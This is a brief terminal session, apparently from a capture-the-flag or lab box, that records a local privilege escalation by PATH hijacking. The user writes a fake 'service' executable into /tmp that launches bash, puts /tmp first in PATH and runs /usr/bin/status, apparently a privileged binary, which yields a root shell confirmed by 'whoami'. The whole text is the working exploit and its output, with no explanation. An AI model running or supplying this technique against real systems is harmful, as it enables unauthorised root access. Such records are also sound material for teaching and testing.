
```
jose@midnight:/$ cd /tmp
jose@midnight:/tmp$ which bash
/usr/bin/bash
jose@midnight:/tmp$ echo "/usr/bin/bash" > service
jose@midnight:/tmp$ chmod +x service
jose@midnight:/tmp$ export PATH=/tmp:$PATH
jose@midnight:/tmp$ /usr/bin/status
root@midnight:/tmp# whoami
root
```

